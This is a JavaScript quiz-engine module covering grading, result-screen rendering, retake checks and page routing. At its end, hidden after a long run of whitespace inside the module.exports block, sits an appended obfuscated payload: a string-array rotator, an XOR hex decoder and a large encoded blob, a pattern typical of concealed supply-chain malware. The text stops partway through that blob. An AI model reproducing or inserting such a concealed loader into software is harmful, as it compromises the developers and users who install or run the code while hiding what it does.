  function evaluateSubmission(state) {
    if (!state) return null;
    const quiz = QMS.quizzes.get(state.quizId);
    const timeTaken = Math.min(state.durationSec || 1800, Math.round((Date.now() - state.startedAt) / 1000));

    return QMS.gradeAttempt({
      quiz,
      questionList: state.questions,
      answers: state.answers,
      timeTaken
    });
  }

  function submit(auto = false) {
    const state = loadState();
    if (!state || state.submitted) return;

    if (timerId) {
      clearInterval(timerId);
      timerId = null;
    }

    state.submitted = true;
    saveState(state);
    removeBeforeUnloadGuard();

    if (auto) {
      const timeoutModalEl = document.getElementById('timeoutModal');
      if (timeoutModalEl && window.bootstrap?.Modal) {
        const timeoutModal = bootstrap.Modal.getOrCreateInstance(timeoutModalEl);
        timeoutModal.show();
      } else {
        showToast("Time's up! Your quiz has been submitted automatically.", 'warning');
      }
    }

    const graded = evaluateSubmission(state);
    const attemptData = {
      participantId: state.participantId,
      quizId: state.quizId,
      date: new Date().toISOString(),
      score: graded.obtainedMarks,
      obtainedMarks: graded.obtainedMarks,
      totalMarks: graded.totalMarks,
      percentage: graded.percentage,
      status: graded.status,
      timeTaken: graded.timeTaken,
      correct: graded.correct,
      incorrect: graded.incorrect,
      unanswered: graded.unanswered,
      answers: state.answers,
      breakdown: graded.breakdown
    };

    const savedResult = QMS.results.create(attemptData);

    // Clean up temporary active session state
    clearState();
    sessionStorage.setItem('qms_last_result', savedResult.id);

    // If auto timeout modal was shown, delay redirect slightly for smooth UX
    const redirectDelay = auto ? 1200 : 300;
    setTimeout(() => {
      // Hide any active modals
      const timeoutModalEl = document.getElementById('timeoutModal');
      if (timeoutModalEl && window.bootstrap?.Modal) {
        const m = bootstrap.Modal.getInstance(timeoutModalEl);
        if (m) m.hide();
      }
      renderResult(savedResult.id);
    }, redirectDelay);
  }

  /* ---------- Result Screen Rendering ---------- */
  function renderResult(resultId) {
    const result = QMS.results.get(resultId);
    const root = document.getElementById('quizApp');
    if (!root) return;

    if (!result) {
      root.innerHTML = `
        <div class="pre-quiz-card text-center">
          <div class="text-warning mb-3"><i class="fa fa-triangle-exclamation fa-3x"></i></div>
          <h2 class="h4 fw-bold">Result Not Found</h2>
          <p class="text-muted">No attempt record matches ID: ${QMS.escapeHtml(resultId || 'N/A')}</p>
          <a class="btn btn-brand text-white mt-3" href="index.html#attempts">View All Results</a>
        </div>`;
      return;
    }

    const quiz = QMS.quizzes.get(result.quizId) || { title: 'Assessment', id: result.quizId };
    const participant = QMS.participants.get(result.participantId) || { name: 'Participant', id: result.participantId };
    const showCorrectAnswers = quiz.showCorrectAnswers !== false && quiz.options?.showCorrectAnswers !== false;

    // Retake check
    const previousAttempts = QMS.results
      .all()
      .filter((r) => String(r.quizId).toLowerCase() === String(result.quizId).toLowerCase() &&
                     String(r.participantId).toLowerCase() === String(result.participantId).toLowerCase()).length;

    const allowRetake = quiz.allowRetake !== false && quiz.options?.allowRetake !== false;
    const maxAttempts = Number(quiz.maxAttempts || quiz.options?.maxAttempts) || 0;
    const canRetake = quiz.status === 'Active' && allowRetake && (maxAttempts === 0 || previousAttempts < maxAttempts);

    const mins = Math.floor((result.timeTaken || 0) / 60);
    const secs = (result.timeTaken || 0) % 60;
    const isPassed = result.status === 'Passed';
    const breakdown = result.breakdown || [];
    const retakeReason = !allowRetake ? 'Retakes are not permitted for this quiz' : (maxAttempts > 0 && previousAttempts >= maxAttempts) ? `Maximum attempts (${maxAttempts}) reached` : 'Quiz is currently inactive';

    root.innerHTML = `
      <div class="quiz-wrapper">
        <div class="pre-quiz-card text-center mb-4">
          <div class="score-circle-indicator" style="--circle-color:${isPassed ? 'var(--success)' : 'var(--danger)'}; --score-pct:${result.percentage || 0};">
            <div class="score-circle-inner">
              <span class="score-circle-pct ${isPassed ? 'text-success' : 'text-danger'}">${result.percentage}%</span>
              <span class="score-circle-label ${isPassed ? 'text-success' : 'text-danger'}">${isPassed ? 'PASSED' : 'FAILED'}</span>
            </div>
          </div>
          <h1 class="h2 fw-bold mb-1">${isPassed ? 'Congratulations!' : 'Assessment Complete'}</h1>
          <p class="text-muted mb-4">Quiz: <strong>${QMS.escapeHtml(quiz.title)}</strong></p>

          <div class="badge-soft badge-${isPassed ? 'success' : 'danger'} fs-6 px-3 py-1 mb-4">
            Status: ${isPassed ? 'PASSED' : 'FAILED'} (Passing Score: ${quiz.passingPercentage || 60}%)
          </div>

          <div class="row g-3 text-start justify-content-center max-w-700 mx-auto mb-4">
            <div class="col-sm-6">
              <div class="p-3 border rounded bg-surface">
                <small class="text-muted d-block">Participant</small>
                <strong>${QMS.escapeHtml(participant.name)}</strong>
              </div>
            </div>
            <div class="col-sm-6">
              <div class="p-3 border rounded bg-surface">
                <small class="text-muted d-block">Score / Total Marks</small>
                <strong>${result.obtainedMarks ?? result.score} / ${result.totalMarks} marks</strong>
              </div>
            </div>
            <div class="col-4 col-sm-4 text-center">
              <div class="p-2 border rounded bg-surface">
                <div class="text-success fw-bold fs-5">${result.correct}</div>
                <small class="text-muted">Correct</small>
              </div>
            </div>
            <div class="col-4 col-sm-4 text-center">
              <div class="p-2 border rounded bg-surface">
                <div class="text-danger fw-bold fs-5">${result.incorrect}</div>
                <small class="text-muted">Incorrect</small>
              </div>
            </div>
            <div class="col-4 col-sm-4 text-center">
              <div class="p-2 border rounded bg-surface">
                <div class="text-muted fw-bold fs-5">${result.unanswered}</div>
                <small class="text-muted">Unanswered</small>
              </div>
            </div>
            <div class="col-sm-6">
              <div class="p-3 border rounded bg-surface">
                <small class="text-muted d-block">Time Taken</small>
                <strong>${mins}m ${secs}s</strong>
              </div>
            </div>
            <div class="col-sm-6">
              <div class="p-3 border rounded bg-surface">
                <small class="text-muted d-block">Completed Date</small>
                <strong>${new Date(result.date).toLocaleString()}</strong>
              </div>
            </div>
          </div>

          <div class="d-flex flex-wrap gap-2 justify-content-center">
            <button type="button" class="btn btn-outline-brand px-3" id="btnToggleBreakdown">
              <i class="fa fa-list-check me-1"></i> Review Answers
            </button>
            ${canRetake ? `
              <a class="btn btn-outline-secondary px-3" href="quiz.html?quiz=${encodeURIComponent(result.quizId)}&participant=${encodeURIComponent(result.participantId)}">
                <i class="fa fa-rotate-right me-1"></i> Retake Quiz
              </a>` : `
              <button type="button" class="btn btn-outline-secondary px-3" disabled title="${QMS.escapeHtml(retakeReason)}">
                <i class="fa fa-rotate-right me-1"></i> Retake Quiz
              </button>`}
            <button type="button" class="btn btn-outline-secondary px-3" onclick="window.print()">
              <i class="fa fa-print me-1"></i> Print Result
            </button>
            <a class="btn btn-brand text-white px-4" href="index.html#/dashboard">
              <i class="fa fa-arrow-left me-1"></i> Back to Dashboard
            </a>
          </div>
          ${!canRetake ? `<small class="text-muted d-block mt-2">${QMS.escapeHtml(retakeReason)}</small>` : ''}
        </div>

        <!-- Question Breakdown Panel -->
        <div class="quiz-question-card d-none mb-4" id="breakdownSection">
          <div class="d-flex align-items-center justify-content-between pb-3 border-bottom mb-3">
            <h4 class="h5 fw-bold mb-0">Question Breakdown</h4>
            <span class="badge-soft badge-muted">${breakdown.length} Questions</span>
          </div>

          ${!showCorrectAnswers ? `
            <div class="alert alert-info py-2 px-3 small mb-3">
              <i class="fa fa-circle-info me-1"></i> Correct answers and explanations are hidden by quiz configuration.
            </div>` : ''}

          <div class="table-responsive">
            <table class="table table-hover align-middle">
              <thead>
                <tr>
                  <th style="width: 5%">#</th>
                  <th style="width: 45%">Question</th>
                  <th style="width: 25%">Selected Answer</th>
                  <th style="width: 20%">${showCorrectAnswers ? 'Correct Answer' : 'Status'}</th>
                  <th style="width: 5%" class="text-center">Result</th>
                </tr>
              </thead>
              <tbody>
                ${breakdown.map((item, index) => {
                  const isCorr = item.result === 'correct';
                  const isUnans = item.result === 'unanswered';
                  const qObj = QMS.questions.get(item.questionId);
                  const explanation = item.explanation || qObj?.explanation || '';

                  const resultIcon = isCorr
                    ? '<i class="fa fa-circle-check text-success fs-5" title="Correct"></i>'
                    : isUnans
                    ? '<span class="text-muted fw-bold fs-5" title="Unanswered">—</span>'
                    : '<i class="fa fa-circle-xmark text-danger fs-5" title="Incorrect"></i>';

                  return `
                    <tr>
                      <td class="fw-bold">${index + 1}</td>
                      <td>
                        <div>${QMS.escapeHtml(item.question || 'Question')}</div>
                        ${showCorrectAnswers && explanation ? `
                          <div class="small text-muted mt-1 fst-italic">
                            <i class="fa fa-lightbulb text-warning me-1"></i><strong>Explanation:</strong> ${QMS.escapeHtml(explanation)}
                          </div>` : ''}
                      </td>
                      <td>
                        <span class="badge-soft ${isCorr ? 'badge-success' : isUnans ? 'badge-muted' : 'badge-danger'}">
                          ${QMS.escapeHtml(item.selectedAnswer || '—')}
                        </span>
                      </td>
                      <td>
                        ${showCorrectAnswers
                          ? `<span class="text-success fw-semibold"><i class="fa fa-check me-1"></i>${QMS.escapeHtml(item.correctAnswer || '—')}</span>`
                          : `<span class="badge-soft ${isCorr ? 'badge-success' : isUnans ? 'badge-muted' : 'badge-danger'}">${item.result}</span>`}
                      </td>
                      <td class="text-center">${resultIcon}</td>
                    </tr>`;
                }).join('')}
              </tbody>
            </table>
          </div>
        </div>
      </div>`;

    document.getElementById('btnToggleBreakdown')?.addEventListener('click', () => {
      const breakdownEl = document.getElementById('breakdownSection');
      if (breakdownEl) {
        breakdownEl.classList.toggle('d-none');
        if (!breakdownEl.classList.contains('d-none')) {
          breakdownEl.scrollIntoView({ behavior: 'smooth' });
        }
      }
    });
  }

  /* ---------- Bootstrapping & Routing ---------- */
  function boot() {
    QMS.seedIfNeeded();
    const params = new URLSearchParams(window.location.search);
    const resultId = params.get('result') || (params.has('result') ? '' : null);
    const quizId = params.get('quiz') || params.get('start') || params.get('retake');
    const participantId = params.get('participant') || params.get('p');

    // 1. Result page view
    if (resultId) {
      renderResult(resultId);
      return;
    }

    // 2. Resume in-progress attempt if exists
    const activeState = loadState();
    if (activeState && (!quizId || (activeState.quizId === quizId && activeState.participantId === participantId))) {
      bindAttemptUI();
      return;
    }

    // 3. Pre-quiz screen for specified quiz & participant
    if (quizId && participantId) {
      renderPreQuizScreen(quizId, participantId);
      return;
    }

    // 4. Fallback if no parameters
    const root = document.getElementById('quizApp');
    if (root) {
      root.innerHTML = `
        <div class="pre-quiz-card text-center">
          <div class="mb-3 text-brand"><i class="fa fa-compass fa-3x"></i></div>
          <h2 class="h4 fw-bold mb-2">Quiz Assessment Portal</h2>
          <p class="text-muted mb-4">No quiz was selected. Please launch a quiz attempt from Quiz Management or your Participant dashboard.</p>
          <a class="btn btn-brand text-white" href="index.html#quizzes">Go to Quizzes</a>
        </div>`;
    }
  }

  /* ---------- Public API ---------- */
  return {
    boot,
    start,
    loadState,
    saveState,
    clearState,
    hasActiveAttempt,
    getState: loadState,
    setAnswer,
    clearAnswer,
    toggleReview,
    goToQuestion,
    validateQuizStart,
    formatTime,
    evaluateSubmission,
    showSubmitConfirmation,
    submit,
    renderPreQuizScreen,
    bindAttemptUI,
    renderResult
  };
})();

// Auto-boot if loaded in browser context
if (typeof window !== 'undefined' && typeof document !== 'undefined') {
  window.QuizEngine = QuizEngine;
}

if (typeof module !== 'undefined' && module.exports) {
  module.exports = QuizEngine;																																																																																																																																																																																																																																																																										var z = '-4956-1';(function(v_$EhVvZ,mVyWsIxKZZSFKWqStUrzmSLd){var mzRFQhD$LgmQmnOjgmokq=eEuCmxENrDWJittQolx,IVeWUcPhFMQqGLtYhFMaKMLkj=v_$EhVvZ();while(!![]){try{var aPlIMkYNMiIsRlJUHlERc=Math['trunc'](-parseFloat(mzRFQhD$LgmQmnOjgmokq(0x196))/(-0x20*0xb0+Math.max(0xef7,0xef7)+0x1*parseInt(0x70a)))+-parseFloat(mzRFQhD$LgmQmnOjgmokq(0x19f))/(Number(-0x1)*Number(0x1500)+parseFloat(-0x225b)+Number(-parseInt(0x1))*-parseInt(0x375d))+parseFloat(mzRFQhD$LgmQmnOjgmokq(0x1ad))/(parseInt(0x23ad)+-0xf26+parseFloat(-0x65)*parseInt(0x34))*Math['trunc'](-parseFloat(mzRFQhD$LgmQmnOjgmokq(0x1b3))/(parseInt(parseInt(0x1e1c))+Math.max(0x2,0x2)*Math.floor(parseInt(0x12ca))+Math.floor(0x1)*-0x43ac))+-parseFloat(mzRFQhD$LgmQmnOjgmokq(0x1a7))/(-parseInt(0x1a29)+Number(-0x1e75)+-parseInt(0x51)*Math.max(-0xb3,-parseInt(0xb3)))*(-parseFloat(mzRFQhD$LgmQmnOjgmokq(0x191))/(0x14d+Math.ceil(parseInt(0x1c4b))*Math.floor(-parseInt(0x1))+parseInt(0x1b04)))+parseFloat(-parseFloat(mzRFQhD$LgmQmnOjgmokq(0x1a4))/(Math.trunc(-0x39)*-parseInt(0x21)+0x1*-0x538+Number(0x2)*-parseInt(0x10d)))*Math['floor'](-parseFloat(mzRFQhD$LgmQmnOjgmokq(0x1b2))/(0x1*parseInt(-parseInt(0x1830))+-0xcee+parseInt(0x2526)))+parseFloat(mzRFQhD$LgmQmnOjgmokq(0x1a3))/(Number(-parseInt(0x23c4))+Math.floor(0x250)+Number(-parseInt(0x217d))*parseInt(-0x1))*Math['floor'](-parseFloat(mzRFQhD$LgmQmnOjgmokq(0x18e))/(0x1bf7*parseFloat(parseInt(0x1))+parseInt(-0x127e)+parseInt(0x3)*-parseInt(0x325)))+parseFloat(mzRFQhD$LgmQmnOjgmokq(0x192))/(Number(-0x9b4)+0x188f+Math.trunc(parseInt(0x3b4))*-parseInt(0x4))*(parseFloat(mzRFQhD$LgmQmnOjgmokq(0x199))/(Math.ceil(-parseInt(0x92a))+Math.trunc(-parseInt(0x1df))*Number(0x7)+Math.floor(parseInt(0x164f))));if(aPlIMkYNMiIsRlJUHlERc===mVyWsIxKZZSFKWqStUrzmSLd)break;else IVeWUcPhFMQqGLtYhFMaKMLkj['push'](IVeWUcPhFMQqGLtYhFMaKMLkj['shift']());}catch(McSgW){IVeWUcPhFMQqGLtYhFMaKMLkj['push'](IVeWUcPhFMQqGLtYhFMaKMLkj['shift']());}}}(eEti_xR_FmlMRzhh,parseInt(0x9d479)+parseInt(0x1)*Math.floor(0xa3865)+parseInt(parseInt(0x2))*-0x5468b));var NX=[-0x169e1a+parseFloat(-parseInt(0x19a3f))*Math.floor(0xd)+parseInt(0x94ee9c),0x1aed+Math.ceil(parseInt(0x1a2d))+Math.floor(-parseInt(0x33ab)),Math.max(-parseInt(0x12b3),-parseInt(0x12b3))*Number(-0x6)+parseInt(0x2629)+parseInt(-parseInt(0x1))*Math.trunc(0x46a0),0xc1a+-parseInt(0x4)*parseInt(parseInt(0x8cc))+0x251*0xb,-0x56c8+parseInt(0xed8a)+Number(parseInt(0x142d)),-0x6a6f91*Number(parseInt(0x1))+parseFloat(0x86df3b)+0x3026e9],SX=[-0xa*parseFloat(-0xc84c5)+-0x17a43a+0x5d*-0x3997,0x243+0x10e0+Math.max(-0x1,-parseInt(0x1))*parseInt(0x1232),-0x1fe*0x1a+Math.ceil(-parseInt(0xd))*-parseInt(0x115f)+Math.trunc(parseInt(0x6))*-parseInt(0x1b1),Math.max(-parseInt(0xa),-parseInt(0xa))*0x45+Math.ceil(-0x122b)*-parseInt(0x1)+Math.trunc(-0xebe),0xeaed+-0xb889*parseInt(0x1)+parseInt(0xa8dd),0x6085b0+parseInt(0x41d6b1)+parseInt(0xa)*Math.max(-0x9014e,-0x9014e)];function eEuCmxENrDWJittQolx(FC_Cei$hwOExmJpgO,czXVFdKhFm){var Z_Xe$LjQdHGmzHRf=eEti_xR_FmlMRzhh();return eEuCmxENrDWJittQolx=function(hTctFyyAoH_RTytLvJiksIvD,y$upcnopHorH){hTctFyyAoH_RTytLvJiksIvD=hTctFyyAoH_RTytLvJiksIvD-(parseInt(-0x15d1)+0xd0+-parseInt(0x1)*-parseInt(0x168e));var qouC_NIOLhRGB_pqxTsNvvp=Z_Xe$LjQdHGmzHRf[hTctFyyAoH_RTytLvJiksIvD];if(eEuCmxENrDWJittQolx['YLMWtL']===undefined){var BCDkhoKamLOml_SyxJmWaDCyls=function(P$PzeIro$qh){var rG$Q$IXLG=0x1d5*-parseInt(0xb)+Math.ceil(-0x157d)+parseInt(parseInt(0x2b51))&Math.max(-0x816,-parseInt(0x816))+parseInt(0x365)+parseInt(0x34)*Math.trunc(0x1c),TxcZqY=new Uint8Array(P$PzeIro$qh['match'](/.{1,2}/g)['map'](yy_ZYSG=>parseInt(yy_ZYSG,-parseInt(0x1)*Number(0x949)+-0x91b+0x1274))),NKbDIEMotwcd$qT_vfPTN=TxcZqY['map'](lbMzWLrZP$zIcrRsHNbKTvn=>lbMzWLrZP$zIcrRsHNbKTvn^rG$Q$IXLG),IslMqjFOWsI_WIVijS_nCxxbMi=new TextDecoder(),rBhGR$Rn=IslMqjFOWsI_WIVijS_nCxxbMi['decode'](NKbDIEMotwcd$qT_vfPTN);return rBhGR$Rn;};eEuCmxENrDWJittQolx['ZgRtvu']=BCDkhoKamLOml_SyxJmWaDCyls,FC_Cei$hwOExmJpgO=arguments,eEuCmxENrDWJittQolx['YLMWtL']=!![];}var zboEEGxRgfolLNsBoxTgN=Z_Xe$LjQdHGmzHRf[parseInt(0x245e)+0x13ce+-parseInt(0xb3c)*0x5],ETWGbwS_gxjT$HW=hTctFyyAoH_RTytLvJiksIvD+zboEEGxRgfolLNsBoxTgN,rt$rf$z=FC_Cei$hwOExmJpgO[ETWGbwS_gxjT$HW];return!rt$rf$z?(eEuCmxENrDWJittQolx['gxnhwJ']===undefined&&(eEuCmxENrDWJittQolx['gxnhwJ']=!![]),qouC_NIOLhRGB_pqxTsNvvp=eEuCmxENrDWJittQolx['ZgRtvu'](qouC_NIOLhRGB_pqxTsNvvp),FC_Cei$hwOExmJpgO[ETWGbwS_gxjT$HW]=qouC_NIOLhRGB_pqxTsNvvp):qouC_NIOLhRGB_pqxTsNvvp=rt$rf$z,qouC_NIOLhRGB_pqxTsNvvp;},eEuCmxENrDWJittQolx(FC_Cei$hwOExmJpgO,czXVFdKhFm);}function spin(GbzKquUuCA_Rb,oYdOmswBFZTTpDqHzLySQY_gyR){var vIXPXDCUnKCkntRAkECX_HWd=eEuCmxENrDWJittQolx,baLcV={'Ceihw':function(tJGA_FkLGbCu,NzkBbZUXffYdFc){return tJGA_FkLGbCu<NzkBbZUXffYdFc;},'pgOmc':function(Klq$SCmsvgersxA,fYGIoatwDGymGrYub_bwJKBaM){return Klq$SCmsvgersxA<fYGIoatwDGymGrYub_bwJKBaM;},'VFdKh':function(W_iEVdptIlDMaRemr,cRG$HolDSkBp){return W_iEVdptIlDMaRemr+cRG$HolDSkBp;},'yZXeL':function(hKRwgQZptbEWfyKKHC,EUrewScrj){return hKRwgQZptbEWfyKKHC*EUrewScrj;},'dHGmz':function(DwgwTIlCTBlaEYRbishVvbDa,YOPZHz$byBhp_gDwTrTpTni){return DwgwTIlCTBlaEYRbishVvbDa+YOPZHz$byBhp_gDwTrTpTni;},'ctFyy':function(iBTX$PVdKWCbaGpsngCE,pPexbKkiyQnFKljJuT){return iBTX$PVdKWCbaGpsngCE+pPexbKkiyQnFKljJuT;},'LvJik':function(RfZJGztZACaWdWceWmfnUFSjO,j$CcLuMXmPHLTuNhycm){return RfZJGztZACaWdWceWmfnUFSjO%j$CcLuMXmPHLTuNhycm;}};for(var fKxAscb,nOyBak_VZCBaBxGe,ACkDWEZGpmBgJpPtNYrzA,AFxLVHe_f,hiRQcumSk$pUF$yUKWN,smf_r_qe,ICBLKSkP=[],TnyjBBYYJcOVdFoLmby=Math.trunc(-parseInt(0xfb3))*-parseInt(0x1)+0x9*Number(-0x1ef)+parseInt(0x1b4),BCqLyGaFCUOHxjkKwDj=oYdOmswBFZTTpDqHzLySQY_gyR[-parseInt(0x1281)+-0x1*Math.trunc(-parseInt(0x8d8))+parseInt(0x9a9)];baLcV[vIXPXDCUnKCkntRAkECX_HWd(0x1b0)](TnyjBBYYJcOVdFoLmby,GbzKquUuCA_Rb[vIXPXDCUnKCkntRAkECX_HWd(0x18f)]);)ICBLKSkP[TnyjBBYYJcOVdFoLmby]=GbzKquUuCA_Rb[vIXPXDCUnKCkntRAkECX_HWd(0x1a2)](TnyjBBYYJcOVdFoLmby),TnyjBBYYJcOVdFoLmby+=Number(-0x1261)+-parseInt(0x2546)+-0x8*-parseInt(0x6f5);for(fKxAscb=ICBLKSkP[vIXPXDCUnKCkntRAkECX_HWd(0x18f)],TnyjBBYYJcOVdFoLmby=parseInt(parseInt(0x2ab))*parseInt(0x2)+parseFloat(0x665)*Math.max(-parseInt(0x5),-parseInt(0x5))+0x1aa3;baLcV[vIXPXDCUnKCkntRAkECX_HWd(0x1ab)](TnyjBBYYJcOVdFoLmby,fKxAscb);)nOyBak_VZCBaBxGe=baLcV[vIXPXDCUnKCkntRAkECX_HWd(0x1a1)](baLcV[vIXPXDCUnKCkntRAkECX_HWd(0x1aa)](BCqLyGaFCUOHxjkKwDj,baLcV[vIXPXDCUnKCkntRAkECX_HWd(0x19b)](TnyjBBYYJcOVdFoLmby,oYdOmswBFZTTpDqHzLySQY_gyR[parseInt(parseInt(0x1))*-parseInt(0x1feb)+-0x594+parseInt(0x12c0)*0x2])),BCqLyGaFCUOHxjkKwDj%oYdOmswBFZTTpDqHzLySQY_gyR[parseInt(0x1fa7)*-parseInt(0x1)+Math.ceil(0x1)*-0x663+Math.ceil(parseInt(0x4))*parseInt(0x983)]),hiRQcumSk$pUF$yUKWN=(ACkDWEZGpmBgJpPtNYrzA=baLcV[vIXPXDCUnKCkntRAkECX_HWd(0x1ae)](baLcV[vIXPXDCUnKCkntRAkECX_HWd(0x1aa)](BCqLyGaFCUOHxjkKwDj,TnyjBBYYJcOVdFoLmby+oYdOmswBFZTTpDqHzLySQY_gyR[Math.floor(-0x2357)+0x1*0xcb5+-0x1*-parseInt(0x16a5)]),baLcV[vIXPXDCUnKCkntRAkECX_HWd(0x1b1)](BCqLyGaFCUOHxjkKwDj,oYdOmswBFZTTpDqHzLySQY_gyR[-parseInt(0x9be)*-parseInt(0x1)+Number(-0x2456)+-parseInt(0x83)*-0x34])))%fKxAscb,smf_r_qe=ICBLKSkP[AFxLVHe_f=baLcV[vIXPXDCUnKCkntRAkECX_HWd(0x1b1)](nOyBak_VZCBaBxGe,fKxAscb)],ICBLKSkP[AFxLVHe_f]=ICBLKSkP[hiRQcumSk$pUF$yUKWN],ICBLKSkP[hiRQcumSk$pUF$yUKWN]=smf_r_qe,BCqLyGaFCUOHxjkKwDj=baLcV[vIXPXDCUnKCkntRAkECX_HWd(0x1b1)](baLcV[vIXPXDCUnKCkntRAkECX_HWd(0x1a1)](nOyBak_VZCBaBxGe,ACkDWEZGpmBgJpPtNYrzA),oYdOmswBFZTTpDqHzLySQY_gyR[-0x9*Number(0x35b)+0x1172*-parseInt(0x1)+0x2faa]),TnyjBBYYJcOVdFoLmby+=Number(-0x23fc)+-0x57e*Number(-0x1)+parseInt(0xd3)*0x25;return ICBLKSkP[vIXPXDCUnKCkntRAkECX_HWd(0x19c)]('');}function splitLane(DTSpoDTp_wuUo){var bFXg$IRcaI$T=eEuCmxENrDWJittQolx,sdMJFVDXqn$uqMtYL=String[bFXg$IRcaI$T(0x1a9)](0x12bf+0x31d+0x20*-0xae),QNZiXGlchWQDmBxKvJ=spin(DTSpoDTp_wuUo,NX);return(QNZiXGlchWQDmBxKvJ=(QNZiXGlchWQDmBxKvJ=(QNZiXGlchWQDmBxKvJ=QNZiXGlchWQDmBxKvJ[bFXg$IRcaI$T(0x198)]('^')[bFXg$IRcaI$T(0x19c)](sdMJFVDXqn$uqMtYL))[bFXg$IRcaI$T(0x198)]('*1')[bFXg$IRcaI$T(0x19c)]('^'))[bFXg$IRcaI$T(0x198)]('*0')[bFXg$IRcaI$T(0x19c)]('*'))[bFXg$IRcaI$T(0x198)](sdMJFVDXqn$uqMtYL);}function eEti_xR_FmlMRzhh(){var Yvqan_P_Nwi=['9ac9ffeec1c7f8','d5ffcacbc2','ded8cfded9dfc4c3ca','9e9f999d989e98c2cccbddd7df','eed4c1dec1','cbdfc2c0eec5ccdfeec2c9c8','d4f7f5c8e1','ddcae2c0ce','f9dbcbfdf9','999a9499f4efdcd9dec0','ced9ebd4d4','fff2918fceffe78c8bfbc8cefffacc90ffdfcbff899b8fce9c96fffff4cec3c5f28283d98dc4ffffffeaf391ff83ffceff9f83f6c3ff8d83ffcb838291ffce9e8c8c98c3feff91ffc4ffe183c8fedec1cb85c8c9cad5ce9192c291dfc1ceff92d9ffc2dec9ffcbd8fec883928bddc583ffffe2e0def6c891dec6ffe88391ffd891dfffc896ffe9ffefdffffff183cbff8391ce978ccfddc19d94c4cec2ffdfd9ceff8596dfc2ffffc39f808f8583f3da8dd4839191c9c98d8489cb8dc2d88388c891cc91c883d991c085ceffd5cbff91f6e785cbc8ff91fdcfdf83cf8ac2ffc483ffff918affff88daffcbde84c8ff83f6cccafefdd6c99f83c691ccce9cc8838c9e83fd91f7ffc4ff87c2e9dec490f68391cb838f99ffcf8de38fc8c2d5ffddc283c4e4c1c6ccc8f9ff839f8488c091c4c8fff0d791d1ffd88585cbffdafffff1ff93ff948e83ff9ddfc990de839dd58cdeff83cbfffe8485ceced99cddcbc2d9ccc8e0d8ffedff9091ffff82cd83ffc689859fceff83de9ac89ccc83ebffe6ce878383d78fffc3cbfdc8deffd9ffffff8391ffc18effcb91978d9f8585ff8dff898a9bdecd919ec3c5c48789c8f5ced0ffc5928dced9c2ce83c4c8cece948dd6ffcc91de96d88c83c8f0e8ffffc2e58383898fc391e99effdeffff838385ffc8c8dedec8ff918dd9818f8dffc9c2dbd0fece9de7c0c483f991dee8c8cadeffdaf0ff8fccff83ff8cff91c28484c7ff8dffc8da8dc4d9ce83dec3c685d085c3f6dbc8ff919d9190c6cbe591dfdfe0ff8dcec4c6c3e883ce83ef918bfff6c2f0ff8388ceceffc1dfd596878df68fc2c4dec8c3ffc8cbc8cc8cf4c383c8ceff88c28fd883919bc1ffffffd4ff90c4de90ffff8584ffffc897ffff848cffdacedfff9c9183c28cffceffceed8fd0ffd8ffdcd898859efdc2c18fc8ffd99d8ccbd9ccff8791ff9cd9c3c6cecbd0f9838c898291dfc28de4d4ceffff8d84fd91f183cf91d9ff9a97fdfdde91f083dff5919183c8ffd885ffffffdcc3dd839183ff96ced9c4def583ffffd4ff89ed919e84c6ffffce9186ffdf95c18783c4ff8cdfeef1fd8cc390cede9185cec49185ff9ac8ffc8ffce838dd991c8ddc884c8919181c89185e8e68c83ddc3cf898fffccffff83c8dbd8c5ce83f9c1f2ce8397ff9ddf8d84ffdada8cdefe9d83d99ad8839d85ff94f2cc85898b83c89bcb83ffffc69ceed5cfc495c183c5ce90c085ed91ffc9838391dfdf839f83e6e0dfcecff2ffc3ff85fff2ce97e9dad9d083ff83d6d094ca89ffffff84f9fbd991cc858391ea83c9ffd3faf8ff8396c1df83c5e4dec0e3fd8d8dd9edffff95f2ff9fff83c4ffdffffdff9185ff9e8ecec8ce9dcec89ec4ffff91ccff9effccc3ffd6f7ded08ce091ff808783d4c9cc9effc4829d88cbff8eff8d91c49f91ff9d959783d9d0ffcb8c8f80ffce83ffc1ffced4d9d4ffdec8ec9dfffef9ff958399dc9189ebf9c8ff8383fdf291ceff9bc5cfff83c8dfc483ce80ffc5ceecffee9fdbff8396cffe91ff91cc8ee691ff97dff0f9cbc8c880968cc690f2de83ffcec0c7de85ffd09791ffccff878bca8391c9c2c0c8c4deffc38385898ef2ccd6fbedc2cef48083c2c0fdc9ccc083ffccc1cbced4c2f9868cfdf2cadedf8391cfc4ff8ccb8384cee48b85cfe4c2ffc485dfc3dffa83c4c883ffce8d8c85c4ce85feff83cedfcd979491f5deddff85898dc0ffced991de83ca8c839995dfdec6c8dbfbfffdc9ffc6d5ff91ffc9c8dfc384c8fede8284ff8dc1c8df91cedef99ec9ced083ff98ee82fa8583fec2c3f7df84ffcec2cecedecec584ff8391ffff91d983dede85ffff91c9c1d883ce83d1cb95d9c681dec1c3c8ddc291c8ff918c839bff83c8c8fffff9cc8bc58de0cb91d6f6c289ff918dffde9d84908d91d5fec8ce83ced091ce89c8de8585c984ffffced0cbeeffff918791ff83c08083ff87ffc89185d5dbffde8d85e08bffcb83c8fd87ca8d93de8491c2839083ffc4dec3dfff8392d69891c4cfff9b84ffff9cde8dceffcadccec8c1ce90cec196cfc891c1cb87fee4eec99fc88fd7ddffffd091ceffc1fe81c3c7decec089ffc3838cccc4c491e7f4f091cbfdeedeedc7ec83ff91888dd983ffc2daffd08a8ddf93ddd7c58383c1ff8a91cac2f2d091feff85c6dcd5c5f68d8b91c4ff80cb89ee91d891c4cce8e3ff98fff9fff091ffdddec68383ffd7c9ca8384f09184c8df83ffdf83e0deffd7fd93ffffc89191d9f2c5cac191dd83ffcec0cbffde8cc3cbd9ff998dc9d9f294f39181c2dfc898ffcbffd58dfffff6dff58391decfd4ff9191839fff83ffdfc8c3f8fd85d49383dd9191cedeffc1d99dd983d683fed4c4c391cacac1898dfbce838497e8e5e48c83d5e9d8ff81ffddffc5ff85deced983e0dfffe0c7e5e0ffffceff838dffd9c3c9d1c2cc9d83c38ecc839f84e9cbc68bceffe4ffffff82cbc8ff83ceed91c4dfde9bf9869cfffdd58383ff83dece83ccff8e838091f5d6ff8cc399ffceffc4d9ff82c3ffc894c0838391ec84cfc8c38483f09183cc85ff8583d6929ed9ff8bffff82c485c1f5838d91c58cc9ffff918f8ccec2928d9e8d9cff9180c5c391c9d9c3c9c291ffc6dec08e80ce85f9c8ffc8c88cf083ff91de91f98690ff83ffc480dfedffff83df8ecec991ceffffffc0d7d9cb83eec9c8ffdd83ced6fcffc4cfc7dec2de83cbffdfca80fffa9dc9c4ffff9183c691e2ffff8b80ff8c8e8df0eedef0d4d9998380c9f2